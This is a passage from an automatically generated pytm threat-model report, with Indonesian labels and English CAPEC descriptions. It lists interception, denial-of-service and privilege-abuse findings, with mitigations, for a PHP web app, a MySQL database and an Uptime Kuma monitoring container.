An adversary monitors data streams to or from the target for information gathering purposes. This attack may be undertaken to solely gather sensitive information or to support a further attack against the target. This attack pattern can involve sniffing network traffic as well as other types of data streams (e.g. radio). The adversary can attempt to initiate the establishment of a data stream, influence the nature of the data transmitted, or passively observe the communications as they unfold. In all variants of this attack, the adversary is not the intended recipient of the data stream. In contrast to other means of gathering information (e.g., targeting data leaks), the adversary must actively position himself so as to observe explicit data channels (e.g. network traffic) and read the content.

**Kondisi aturan pytm**

`not target.controls.isEncrypted or (target.source.inScope and not target.isResponse and (not target.controls.authenticatesDestination or not target.controls.checksDestinationRevocation)) or target.tlsVersion < target.sink.minTLSVersion`

**Mitigasi**

Leverage encryption to encode the transmission of data thus making it accessible only to authorized parties.

**Contoh**

Adversary tries to block, manipulate, and steal communications in an attempt to achieve a desired negative technical impact.

**Referensi:** https://capec.mitre.org/data/definitions/117.html, http://cwe.mitre.org/data/definitions/319.html, https://cwe.mitre.org/data/definitions/299.html

### DE03: Sniffing Attacks

- Target: Hasil kueri database
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 132

**Detail**

In this attack pattern, the adversary intercepts information transmitted between two third parties. The adversary must be able to observe, read, and/or hear the communication traffic, but not necessarily block the communication or change its content. The adversary may precipitate or indirectly influence the content of the observed transaction, but is never the intended recipient of the information. Any transmission medium can theoretically be sniffed if the adversary can examine the contents between the sender and recipient.

**Kondisi aturan pytm**

`(target.protocol == 'HTTP' or target.controls.isEncrypted is False) or target.usesVPN is False`

**Mitigasi**

Encrypt sensitive information when transmitted on insecure mediums to prevent interception.

**Contoh**

Attacker knows that the computer/OS/application can request new applications to install, or it periodically checks for an available update. The attacker loads the sniffer set up during Explore phase, and extracts the application code from subsequent communication. The attacker then proceeds to reverse engineer the captured code.

**Referensi:** https://capec.mitre.org/data/definitions/157.html, http://cwe.mitre.org/data/definitions/311.html

### DE01: Interception

- Target: Baca, unggah, ganti, dan hapus gambar produk
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 135

**Detail**

An adversary monitors data streams to or from the target for information gathering purposes. This attack may be undertaken to solely gather sensitive information or to support a further attack against the target. This attack pattern can involve sniffing network traffic as well as other types of data streams (e.g. radio). The adversary can attempt to initiate the establishment of a data stream, influence the nature of the data transmitted, or passively observe the communications as they unfold. In all variants of this attack, the adversary is not the intended recipient of the data stream. In contrast to other means of gathering information (e.g., targeting data leaks), the adversary must actively position himself so as to observe explicit data channels (e.g. network traffic) and read the content.

**Kondisi aturan pytm**

`not target.controls.isEncrypted or (target.source.inScope and not target.isResponse and (not target.controls.authenticatesDestination or not target.controls.checksDestinationRevocation)) or target.tlsVersion < target.sink.minTLSVersion`

**Mitigasi**

Leverage encryption to encode the transmission of data thus making it accessible only to authorized parties.

**Contoh**

Adversary tries to block, manipulate, and steal communications in an attempt to achieve a desired negative technical impact.

**Referensi:** https://capec.mitre.org/data/definitions/117.html, http://cwe.mitre.org/data/definitions/319.html, https://cwe.mitre.org/data/definitions/299.html

### DE03: Sniffing Attacks

- Target: Baca, unggah, ganti, dan hapus gambar produk
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 137

**Detail**

In this attack pattern, the adversary intercepts information transmitted between two third parties. The adversary must be able to observe, read, and/or hear the communication traffic, but not necessarily block the communication or change its content. The adversary may precipitate or indirectly influence the content of the observed transaction, but is never the intended recipient of the information. Any transmission medium can theoretically be sniffed if the adversary can examine the contents between the sender and recipient.

**Kondisi aturan pytm**

`(target.protocol == 'HTTP' or target.controls.isEncrypted is False) or target.usesVPN is False`

**Mitigasi**

Encrypt sensitive information when transmitted on insecure mediums to prevent interception.

**Contoh**

Attacker knows that the computer/OS/application can request new applications to install, or it periodically checks for an available update. The attacker loads the sniffer set up during Explore phase, and extracts the application code from subsequent communication. The attacker then proceeds to reverse engineer the captured code.

**Referensi:** https://capec.mitre.org/data/definitions/157.html, http://cwe.mitre.org/data/definitions/311.html

### DE01: Interception

- Target: Health check HTTP Uptime Kuma ke web:80
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 140

**Detail**

An adversary monitors data streams to or from the target for information gathering purposes. This attack may be undertaken to solely gather sensitive information or to support a further attack against the target. This attack pattern can involve sniffing network traffic as well as other types of data streams (e.g. radio). The adversary can attempt to initiate the establishment of a data stream, influence the nature of the data transmitted, or passively observe the communications as they unfold. In all variants of this attack, the adversary is not the intended recipient of the data stream. In contrast to other means of gathering information (e.g., targeting data leaks), the adversary must actively position himself so as to observe explicit data channels (e.g. network traffic) and read the content.

**Kondisi aturan pytm**

`not target.controls.isEncrypted or (target.source.inScope and not target.isResponse and (not target.controls.authenticatesDestination or not target.controls.checksDestinationRevocation)) or target.tlsVersion < target.sink.minTLSVersion`

**Mitigasi**

Leverage encryption to encode the transmission of data thus making it accessible only to authorized parties.

**Contoh**

Adversary tries to block, manipulate, and steal communications in an attempt to achieve a desired negative technical impact.

**Referensi:** https://capec.mitre.org/data/definitions/117.html, http://cwe.mitre.org/data/definitions/319.html, https://cwe.mitre.org/data/definitions/299.html

### DE03: Sniffing Attacks

- Target: Health check HTTP Uptime Kuma ke web:80
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 142

**Detail**

In this attack pattern, the adversary intercepts information transmitted between two third parties. The adversary must be able to observe, read, and/or hear the communication traffic, but not necessarily block the communication or change its content. The adversary may precipitate or indirectly influence the content of the observed transaction, but is never the intended recipient of the information. Any transmission medium can theoretically be sniffed if the adversary can examine the contents between the sender and recipient.

**Kondisi aturan pytm**

`(target.protocol == 'HTTP' or target.controls.isEncrypted is False) or target.usesVPN is False`

**Mitigasi**

Encrypt sensitive information when transmitted on insecure mediums to prevent interception.

**Contoh**

Attacker knows that the computer/OS/application can request new applications to install, or it periodically checks for an available update. The attacker loads the sniffer set up during Explore phase, and extracts the application code from subsequent communication. The attacker then proceeds to reverse engineer the captured code.

**Referensi:** https://capec.mitre.org/data/definitions/157.html, http://cwe.mitre.org/data/definitions/311.html

### DE01: Interception

- Target: Respons health check HTTP
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 145

**Detail**

An adversary monitors data streams to or from the target for information gathering purposes. This attack may be undertaken to solely gather sensitive information or to support a further attack against the target. This attack pattern can involve sniffing network traffic as well as other types of data streams (e.g. radio). The adversary can attempt to initiate the establishment of a data stream, influence the nature of the data transmitted, or passively observe the communications as they unfold. In all variants of this attack, the adversary is not the intended recipient of the data stream. In contrast to other means of gathering information (e.g., targeting data leaks), the adversary must actively position himself so as to observe explicit data channels (e.g. network traffic) and read the content.

**Kondisi aturan pytm**

`not target.controls.isEncrypted or (target.source.inScope and not target.isResponse and (not target.controls.authenticatesDestination or not target.controls.checksDestinationRevocation)) or target.tlsVersion < target.sink.minTLSVersion`

**Mitigasi**

Leverage encryption to encode the transmission of data thus making it accessible only to authorized parties.

**Contoh**

Adversary tries to block, manipulate, and steal communications in an attempt to achieve a desired negative technical impact.

**Referensi:** https://capec.mitre.org/data/definitions/117.html, http://cwe.mitre.org/data/definitions/319.html, https://cwe.mitre.org/data/definitions/299.html

### DE03: Sniffing Attacks

- Target: Respons health check HTTP
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 147

**Detail**

In this attack pattern, the adversary intercepts information transmitted between two third parties. The adversary must be able to observe, read, and/or hear the communication traffic, but not necessarily block the communication or change its content. The adversary may precipitate or indirectly influence the content of the observed transaction, but is never the intended recipient of the information. Any transmission medium can theoretically be sniffed if the adversary can examine the contents between the sender and recipient.

**Kondisi aturan pytm**

`(target.protocol == 'HTTP' or target.controls.isEncrypted is False) or target.usesVPN is False`

**Mitigasi**

Encrypt sensitive information when transmitted on insecure mediums to prevent interception.

**Contoh**

Attacker knows that the computer/OS/application can request new applications to install, or it periodically checks for an available update. The attacker loads the sniffer set up during Explore phase, and extracts the application code from subsequent communication. The attacker then proceeds to reverse engineer the captured code.

**Referensi:** https://capec.mitre.org/data/definitions/157.html, http://cwe.mitre.org/data/definitions/311.html

## Denial of Service (8)

### DO01: Flooding

- Target: Kontainer Web (Apache + PHP 8.2)
- Severity: Medium
- Likelihood: High
- Pytm finding ID: 10

**Detail**

An adversary consumes the resources of a target by rapidly engaging in a large number of interactions with the target. This type of attack generally exposes a weakness in rate limiting or flow. When successful this attack prevents legitimate users from accessing the service and can cause the target to crash. This attack differs from resource depletion through leaks or allocations in that the latter attacks do not rely on the volume of requests made to the target but instead focus on manipulation of the target's operations. The key factor in a flooding attack is the number of requests the adversary can make in a given period of time. The greater this number, the more likely an attack is to succeed against a given target.

**Kondisi aturan pytm**

`target.controls.handlesResourceConsumption is False or target.controls.isResilient is False`

**Mitigasi**

Ensure that protocols have specific limits of scale configured. Specify expectations for capabilities and dictate which behaviors are acceptable when resource allocation reaches limits. Uniformly throttle all requests in order to make it more difficult to consume resources more quickly than they can again be freed.

**Contoh**

Adversary tries to bring a network or service down by flooding it with large amounts of traffic.

**Referensi:** https://capec.mitre.org/data/definitions/125.html, http://cwe.mitre.org/data/definitions/404.html, http://cwe.mitre.org/data/definitions/770.html

### DO02: Excessive Allocation

- Target: Kontainer Web (Apache + PHP 8.2)
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 12

**Detail**

An adversary causes the target to allocate excessive resources to servicing the attackers' request, thereby reducing the resources available for legitimate services and degrading or denying services. Usually, this attack focuses on memory allocation, but any finite resource on the target could be the attacked, including bandwidth, processing cycles, or other resources. This attack does not attempt to force this allocation through a large number of requests (that would be Resource Depletion through Flooding) but instead uses one or a small number of requests that are carefully formatted to force the target to allocate excessive resources to service this request(s). Often this attack takes advantage of a bug in the target to cause the target to allocate resources vastly beyond what would be needed for a normal request.

**Kondisi aturan pytm**

`target.controls.handlesResourceConsumption is False`

**Mitigasi**

Limit the amount of resources that are accessible to unprivileged users. Assume all input is malicious. Consider all potentially relevant properties when validating input. Consider uniformly throttling all requests in order to make it more difficult to consume resources more quickly than they can again be freed. Use resource-limiting settings, if possible.

**Contoh**

In an Integer Attack, the adversary could cause a variable that controls allocation for a request to hold an excessively large value. Excessive allocation of resources can render a service degraded or unavailable to legitimate users and can even lead to crashing of the target.

**Referensi:** https://capec.mitre.org/data/definitions/130.html, http://cwe.mitre.org/data/definitions/770.html, http://cwe.mitre.org/data/definitions/404.html

### INP34: SOAP Array Overflow

- Target: Kontainer Web (Apache + PHP 8.2)
- Severity: High
- Likelihood: Medium
- Pytm finding ID: 44

**Detail**

An attacker sends a SOAP request with an array whose actual length exceeds the length indicated in the request. When a data structure including a SOAP array is instantiated, the sender transmits the size of the array as an explicit parameter along with the data. If the server processing the transmission naively trusts the specified size, then an attacker can intentionally understate the size of the array, possibly resulting in a buffer overflow if the server attempts to read the entire data set into the memory it allocated for a smaller array. This, in turn, can lead to a server crash or even the execution of arbitrary code.

**Kondisi aturan pytm**

`target.controls.checksInputBounds is False`

**Mitigasi**

If the server either verifies the correctness of the stated array size or if the server stops processing an array once the stated number of elements have been read, regardless of the actual array size, then this attack will fail. The former detects the malformed SOAP message while the latter ensures that the server does not attempt to load more data than was allocated for.

**Contoh**

Refer to this example - http://projects.webappsec.org/w/page/13246962/SOAP%20Array%20Abuse

**Referensi:** https://capec.mitre.org/data/definitions/256.html

### DO02: Excessive Allocation

- Target: Kontainer Database MySQL 8.0 (db_bkm)
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 51

**Detail**

An adversary causes the target to allocate excessive resources to servicing the attackers' request, thereby reducing the resources available for legitimate services and degrading or denying services. Usually, this attack focuses on memory allocation, but any finite resource on the target could be the attacked, including bandwidth, processing cycles, or other resources. This attack does not attempt to force this allocation through a large number of requests (that would be Resource Depletion through Flooding) but instead uses one or a small number of requests that are carefully formatted to force the target to allocate excessive resources to service this request(s). Often this attack takes advantage of a bug in the target to cause the target to allocate resources vastly beyond what would be needed for a normal request.

**Kondisi aturan pytm**

`target.controls.handlesResourceConsumption is False`

**Mitigasi**

Limit the amount of resources that are accessible to unprivileged users. Assume all input is malicious. Consider all potentially relevant properties when validating input. Consider uniformly throttling all requests in order to make it more difficult to consume resources more quickly than they can again be freed. Use resource-limiting settings, if possible.

**Contoh**

In an Integer Attack, the adversary could cause a variable that controls allocation for a request to hold an excessively large value. Excessive allocation of resources can render a service degraded or unavailable to legitimate users and can even lead to crashing of the target.

**Referensi:** https://capec.mitre.org/data/definitions/130.html, http://cwe.mitre.org/data/definitions/770.html, http://cwe.mitre.org/data/definitions/404.html

### DO02: Excessive Allocation

- Target: Direktori gambar produk images/
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 55

**Detail**

An adversary causes the target to allocate excessive resources to servicing the attackers' request, thereby reducing the resources available for legitimate services and degrading or denying services. Usually, this attack focuses on memory allocation, but any finite resource on the target could be the attacked, including bandwidth, processing cycles, or other resources. This attack does not attempt to force this allocation through a large number of requests (that would be Resource Depletion through Flooding) but instead uses one or a small number of requests that are carefully formatted to force the target to allocate excessive resources to service this request(s). Often this attack takes advantage of a bug in the target to cause the target to allocate resources vastly beyond what would be needed for a normal request.

**Kondisi aturan pytm**

`target.controls.handlesResourceConsumption is False`

**Mitigasi**

Limit the amount of resources that are accessible to unprivileged users. Assume all input is malicious. Consider all potentially relevant properties when validating input. Consider uniformly throttling all requests in order to make it more difficult to consume resources more quickly than they can again be freed. Use resource-limiting settings, if possible.

**Contoh**

In an Integer Attack, the adversary could cause a variable that controls allocation for a request to hold an excessively large value. Excessive allocation of resources can render a service degraded or unavailable to legitimate users and can even lead to crashing of the target.

**Referensi:** https://capec.mitre.org/data/definitions/130.html, http://cwe.mitre.org/data/definitions/770.html, http://cwe.mitre.org/data/definitions/404.html

### DO01: Flooding

- Target: Kontainer Monitoring (Uptime Kuma)
- Severity: Medium
- Likelihood: High
- Pytm finding ID: 65

**Detail**

An adversary consumes the resources of a target by rapidly engaging in a large number of interactions with the target. This type of attack generally exposes a weakness in rate limiting or flow. When successful this attack prevents legitimate users from accessing the service and can cause the target to crash. This attack differs from resource depletion through leaks or allocations in that the latter attacks do not rely on the volume of requests made to the target but instead focus on manipulation of the target's operations. The key factor in a flooding attack is the number of requests the adversary can make in a given period of time. The greater this number, the more likely an attack is to succeed against a given target.

**Kondisi aturan pytm**

`target.controls.handlesResourceConsumption is False or target.controls.isResilient is False`

**Mitigasi**

Ensure that protocols have specific limits of scale configured. Specify expectations for capabilities and dictate which behaviors are acceptable when resource allocation reaches limits. Uniformly throttle all requests in order to make it more difficult to consume resources more quickly than they can again be freed.

**Contoh**

Adversary tries to bring a network or service down by flooding it with large amounts of traffic.

**Referensi:** https://capec.mitre.org/data/definitions/125.html, http://cwe.mitre.org/data/definitions/404.html, http://cwe.mitre.org/data/definitions/770.html

### DO02: Excessive Allocation

- Target: Kontainer Monitoring (Uptime Kuma)
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 67

**Detail**

An adversary causes the target to allocate excessive resources to servicing the attackers' request, thereby reducing the resources available for legitimate services and degrading or denying services. Usually, this attack focuses on memory allocation, but any finite resource on the target could be the attacked, including bandwidth, processing cycles, or other resources. This attack does not attempt to force this allocation through a large number of requests (that would be Resource Depletion through Flooding) but instead uses one or a small number of requests that are carefully formatted to force the target to allocate excessive resources to service this request(s). Often this attack takes advantage of a bug in the target to cause the target to allocate resources vastly beyond what would be needed for a normal request.

**Kondisi aturan pytm**

`target.controls.handlesResourceConsumption is False`

**Mitigasi**

Limit the amount of resources that are accessible to unprivileged users. Assume all input is malicious. Consider all potentially relevant properties when validating input. Consider uniformly throttling all requests in order to make it more difficult to consume resources more quickly than they can again be freed. Use resource-limiting settings, if possible.

**Contoh**

In an Integer Attack, the adversary could cause a variable that controls allocation for a request to hold an excessively large value. Excessive allocation of resources can render a service degraded or unavailable to legitimate users and can even lead to crashing of the target.

**Referensi:** https://capec.mitre.org/data/definitions/130.html, http://cwe.mitre.org/data/definitions/770.html, http://cwe.mitre.org/data/definitions/404.html

### INP34: SOAP Array Overflow

- Target: Kontainer Monitoring (Uptime Kuma)
- Severity: High
- Likelihood: Medium
- Pytm finding ID: 98

**Detail**

An attacker sends a SOAP request with an array whose actual length exceeds the length indicated in the request. When a data structure including a SOAP array is instantiated, the sender transmits the size of the array as an explicit parameter along with the data. If the server processing the transmission naively trusts the specified size, then an attacker can intentionally understate the size of the array, possibly resulting in a buffer overflow if the server attempts to read the entire data set into the memory it allocated for a smaller array. This, in turn, can lead to a server crash or even the execution of arbitrary code.

**Kondisi aturan pytm**

`target.controls.checksInputBounds is False`

**Mitigasi**

If the server either verifies the correctness of the stated array size or if the server stops processing an array once the stated number of elements have been read, regardless of the actual array size, then this attack will fail. The former detects the malformed SOAP message while the latter ensures that the server does not attempt to load more data than was allocated for.

**Contoh**

Refer to this example - http://projects.webappsec.org/w/page/13246962/SOAP%20Array%20Abuse

**Referensi:** https://capec.mitre.org/data/definitions/256.html

## Elevation of Privilege (10)

### AA01: Authentication Abuse/ByPass

- Target: Kontainer Web (Apache + PHP 8.2)
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 6

**Detail**

An attacker obtains unauthorized access to an application, service or device either through knowledge of the inherent weaknesses of an authentication mechanism, or by exploiting a flaw in the authentication scheme's implementation. In such an attack an authentication mechanism is functioning but a carefully controlled sequence of events causes the mechanism to grant access to the attacker. This attack may exploit assumptions made by the target's authentication procedures, such as assumptions regarding trust relationships or assumptions regarding the generation of secret values. This attack differs from Authentication Bypass attacks in that Authentication Abuse allows the attacker to be certified as a valid user through illegitimate means, while Authentication Bypass allows the user to access protected material without ever being certified as an authenticated user. This attack does not rely on prior sessions established by successfully authenticating users, as relied upon for the Exploitation of Session Variables, Resource IDs and other Trusted Credentials attack patterns.

**Kondisi aturan pytm**

`target.controls.authenticatesSource is False`

**Mitigasi**

Use strong authentication and authorization mechanisms. A proven protocol is OAuth 2.0, which enables a third-party application to obtain limited access to an API.

**Contoh**

An adversary that has previously obtained unauthorized access to certain device resources, uses that access to obtain information such as location and network information.

**Referensi:** https://capec.mitre.org/data/definitions/114.html, http://cwe.mitre.org/data/definitions/287.html

### AC01: Privilege Abuse

- Target: Kontainer Web (Apache + PHP 8.2)
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 9

**Detail**

An adversary is able to exploit features of the target that should be reserved for privileged users or administrators but are exposed to use by lower or non-privileged accounts. Access to sensitive information and functionality must be controlled to ensure that only authorized users are able to access these resources. If access control mechanisms are absent or misconfigured, a user may be able to access resources that are intended only for higher level users. An adversary may be able to exploit this to utilize a less trusted account to gain information and perform activities reserved for more trusted accounts. This attack differs from privilege escalation and other privilege stealing attacks in that the adversary never actually escalates their privileges but instead is able to use a lesser degree of privilege to access resources that should be (but are not) reserved for higher privilege accounts. Likewise, the adversary does not exploit trust or subvert systems - all control functionality is working as configured but the configuration does not adequately protect sensitive resources at an appropriate level.

**Kondisi aturan pytm**

`target.controls.hasAccessControl is False or target.controls.authorizesSource is False`

**Mitigasi**

Use strong authentication and authorization mechanisms. A proven protocol is OAuth 2.0, which enables a third-party application to obtain limited access to an API.

**Contoh**

An adversary that has previously obtained unauthorized access to certain device resources, uses that access to obtain information such as location and network information.

**Referensi:** https://capec.mitre.org/data/definitions/122.html, http://cwe.mitre.org/data/definitions/732.html, http://cwe.mitre.org/data/definitions/269.html

### AC07: Exploiting Incorrectly Configured Access Control Security Levels

- Target: Kontainer Web (Apache + PHP 8.2)
- Severity: Medium
- Likelihood: High
- Pytm finding ID: 23

**Detail**

An attacker exploits a weakness in the configuration of access controls and is able to bypass the intended protection that these measures guard against and thereby obtain unauthorized access to the system or network. Sensitive functionality should always be protected with access controls. However configuring all but the most trivial access control systems can be very complicated and there are many opportunities for mistakes. If an attacker can learn of incorrectly configured access security settings, they may be able to exploit this in an attack. Most commonly, attackers would take advantage of controls that provided too little protection for sensitive activities in order to perform actions that should be denied to them. In some circumstances, an attacker may be able to take advantage of overly restrictive access control policies, initiating denial of services (if an application locks because it unexpectedly failed to be granted access) or causing other legitimate actions to fail due to security. The latter class of attacks, however, is usually less severe and easier to detect than attacks based on inadequate security restrictions. This attack pattern differs from CAPEC 1, Accessing Functionality Not Properly Constrained by ACLs in that the latter describes attacks where sensitive functionality lacks access controls, where, in this pattern, the access control is present, but incorrectly configured.

**Kondisi aturan pytm**

`target.controls.hasAccessControl is False`

**Mitigasi**

Design: Configure the access control correctly.

**Contoh**

For example, an incorrectly configured Web server, may allow unauthorized access to it, thus threaten the security of the Web application.

**Referensi:** https://capec.mitre.org/data/definitions/180.html, http://cwe.mitre.org/data/definitions/732.html

### AC09: Functionality Misuse

- Target: Kontainer Web (Apache + PHP 8.2)
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 35

**Detail**

An adversary leverages a legitimate capability of an application in such a way as to achieve a negative technical impact. The system functionality is not altered or modified but used in a way that was not intended. This is often accomplished through the overuse of a specific functionality or by leveraging functionality with design flaws that enables the adversary to gain access to unauthorized, sensitive data.

**Kondisi aturan pytm**

`target.controls.hasAccessControl is False or target.controls.authorizesSource is False`

**Mitigasi**

Perform comprehensive threat modeling, a process of identifying, evaluating, and mitigating potential threats to the application. This effort can help reveal potentially obscure application functionality that can be manipulated for malicious purposes.When implementing security features, consider how they can be misused and compromised.

**Contoh**

An attacker clicks on the 'forgot password' and is presented with a single security question. The question is regarding the name of the first dog of the user. The system does not limit the number of attempts to provide the dog's name. An attacker goes through a list of 100 most popular dog names and finds the right name, thus getting the ability to reset the password and access the system.

**Referensi:** https://capec.mitre.org/data/definitions/212.html

### AC01: Privilege Abuse

- Target: Kontainer Database MySQL 8.0 (db_bkm)
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 50

**Detail**

An adversary is able to exploit features of the target that should be reserved for privileged users or administrators but are exposed to use by lower or non-privileged accounts. Access to sensitive information and functionality must be controlled to ensure that only authorized users are able to access these resources. If access control mechanisms are absent or misconfigured, a user may be able to access resources that are intended only for higher level users. An adversary may be able to exploit this to utilize a less trusted account to gain information and perform activities reserved for more trusted accounts. This attack differs from privilege escalation and other privilege stealing attacks in that the adversary never actually escalates their privileges but instead is able to use a lesser degree of privilege to access resources that should be (but are not) reserved for higher privilege accounts. Likewise, the adversary does not exploit trust or subvert systems - all control functionality is working as configured but the configuration does not adequately protect sensitive resources at an appropriate level.

**Kondisi aturan pytm**

`target.controls.hasAccessControl is False or target.controls.authorizesSource is False`

**Mitigasi**

Use strong authentication and authorization mechanisms. A proven protocol is OAuth 2.0, which enables a third-party application to obtain limited access to an API.

**Contoh**

An adversary that has previously obtained unauthorized access to certain device resources, uses that access to obtain information such as location and network information.

**Referensi:** https://capec.mitre.org/data/definitions/122.html, http://cwe.mitre.org/data/definitions/732.html, http://cwe.mitre.org/data/definitions/269.html

### AC01: Privilege Abuse

- Target: Direktori gambar produk images/
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 54

**Detail**

An adversary is able to exploit features of the target that should be reserved for privileged users or administrators but are exposed to use by lower or non-privileged accounts. Access to sensitive information and functionality must be controlled to ensure that only authorized users are able to access these resources. If access control mechanisms are absent or misconfigured, a user may be able to access resources that are intended only for higher level users. An adversary may be able to exploit this to utilize a less trusted account to gain information and perform activities reserved for more trusted accounts. This attack differs from privilege escalation and other privilege stealing attacks in that the adversary never actually escalates their privileges but instead is able to use a lesser degree of privilege to access resources that should be (but are not) reserved for higher privilege accounts. Likewise, the adversary does not exploit trust or subvert systems - all control functionality is working as configured but the configuration does not adequately protect sensitive resources at an appropriate level.

**Kondisi aturan pytm**

`target.controls.hasAccessControl is False or target.controls.authorizesSource is False`

**Mitigasi**

Use strong authentication and authorization mechanisms. A proven protocol is OAuth 2.0, which enables a third-party application to obtain limited access to an API.

**Contoh**

An adversary that has previously obtained unauthorized access to certain device resources, uses that access to obtain information such as location and network information.

**Referensi:** https://capec.mitre.org/data/definitions/122.html, http://cwe.mitre.org/data/definitions/732.html, http://cwe.mitre.org/data/definitions/269.html

### AA01: Authentication Abuse/ByPass

- Target: Kontainer Monitoring (Uptime Kuma)
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 61

**Detail**

An attacker obtains unauthorized access to an application, service or device either through knowledge of the inherent weaknesses of an authentication mechanism, or by exploiting a flaw in the authentication scheme's implementation. In such an attack an authentication mechanism is functioning but a carefully controlled sequence of events causes the mechanism to grant access to the attacker. This attack may exploit assumptions made by the target's authentication procedures, such as assumptions regarding trust relationships or assumptions regarding the generation of secret values. This attack differs from Authentication Bypass attacks in that Authentication Abuse allows the attacker to be certified as a valid user through illegitimate means, while Authentication Bypass allows the user to access protected material without ever being certified as an authenticated user. This attack does not rely on prior sessions established by successfully authenticating users, as relied upon for the Exploitation of Session Variables, Resource IDs and other Trusted Credentials attack patterns.

**Kondisi aturan pytm**

`target.controls.authenticatesSource is False`

**Mitigasi**

Use strong authentication and authorization mechanisms. A proven protocol is OAuth 2.0, which enables a third-party application to obtain limited access to an API.

**Contoh**

An adversary that has previously obtained unauthorized access to certain device resources, uses that access to obtain information such as location and network information.

**Referensi:** https://capec.mitre.org/data/definitions/114.html, http://cwe.mitre.org/data/definitions/287.html

### AC01: Privilege Abuse

- Target: Kontainer Monitoring (Uptime Kuma)
- Severity: Medium
- Likelihood: Tidak tersedia
- Pytm finding ID: 64

**Detail**

An adversary is able to exploit features of the target that should be reserved for privileged users or administrators but are exposed to use by lower or non-privileged accounts. Access to sensitive information and functionality must be controlled to ensure that only authorized users are able to access these resources. If access control mechanisms are absent or misconfigured, a user may be able to access resources that are intended only for higher level users. An adversary may be able to exploit this to utilize a less trusted account to gain information and perform activities reserved for more trusted accounts. This attack differs from privilege escalation and other privilege stealing attacks in that the adversary never actually escalates their privileges but instead is able to use a lesser degree of privilege to access resources that should be (but are not) reserved for higher privilege accounts. Likewise, the adversary does not exploit trust or subvert systems - all control functionality is working as configured but the configuration does not adequately protect sensitive resources at an appropriate level.

**Kondisi aturan pytm**

`target.controls.hasAccessControl is False or target.controls.authorizesSource is False`

**Mitigasi**

Use strong authentication and authorization mechanisms. A proven protocol is OAuth 2.0, which enables a third-party application to obtain limited access to an API.

**Contoh**

An adversary that has previously obtained unauthorized access to certain device resources, uses that access to obtain information such as location and network information.

**Referensi:** https://capec.mitre.org/data/definitions/122.html, http://cwe.mitre.org/data/definitions/732.html, http://cwe.mitre.org/data/definitions/269.html

### AC07: Exploiting Incorrectly Configured Access Control Security Levels

- Target: Kontainer Monitoring (Uptime Kuma)
- Severity: Medium
- Likelihood: High
- Pytm finding ID: 78

**Detail**

An attacker exploits a weakness in the configuration of access controls and is able to bypass the intended protection that these measures guard against and thereby obtain unauthorized access to the system or network. Sensitive functionality should always be protected with access controls. However configuring all but the most trivial access control systems can be very complicated and there are many opportunities for mistakes. If an attacker can learn of incorrectly configured access security settings, they may be able to exploit this in an attack. Most commonly, attackers would take advantage of controls that provided too little protection for sensitive activities in order to perform actions that should be denied to them. In some circumstances, an attacker may be able to take advantage of overly restrictive access control policies, initiating denial of services (if an application locks because it unexpectedly failed to be granted access) or causing other legitimate actions to fail due to security. The latter class of attacks, however, is usually less severe and easier to detect than attacks based on inadequate security restrictions. This attack pattern differs from CAPEC 1, Accessing Functionality Not Properly Constrained by ACLs in that the latter describes attacks where sensitive functionality lacks access controls, where, in this pattern, the access control is present, but incorrectly configured.

**Kondisi aturan pytm**

`target.controls.hasAccessControl is False`

**Mitigasi**

Design: Configure the access control correctly.

**Contoh**

For example, an incorrectly configured Web server, may allow unauthorized access to it, thus threaten the security of the Web application.

**Referensi:** https://capec.mitre.org/data/definitions/180.html, http://cwe.mitre.org/data/definitions/732.html

### AC09: Functionality Misuse

- Target: Kontainer Monitoring (Uptime Kuma)
- Severity: Medium
- Likelihood: Medium
- Pytm finding ID: 89

**Detail**

An adversary leverages a legitimate capability of an application in such a way as to achieve a negative technical impact. The system functionality is not altered or modified but used in a way that was not intended. This is often accomplished through the overuse of a specific functionality or by leveraging functionality with design flaws that enables the adversary to gain access to unauthorized, sensitive data.

**Kondisi aturan pytm**

`target.controls.hasAccessControl is False or target.controls.authorizesSource is False`

**Mitigasi**

Perform comprehensive threat modeling, a process of identifying, evaluating, and mitigating potential threats to the application. This effort can help reveal potentially obscure application functionality that can be manipulated for malicious purposes.When implementing security features, consider how they can be misused and compromised.

**Contoh**

An attacker clicks on the 'forgot password' and is presented with a single security question. The question is regarding the name of the first dog of the user. The system does not limit the number of attempts to provide the dog's name. An attacker goes through a list of 100 most popular dog names and finds the right name, thus getting the ability to reset the password and access the system.

**Referensi:** https://capec.mitre.org/data/definitions/212.html

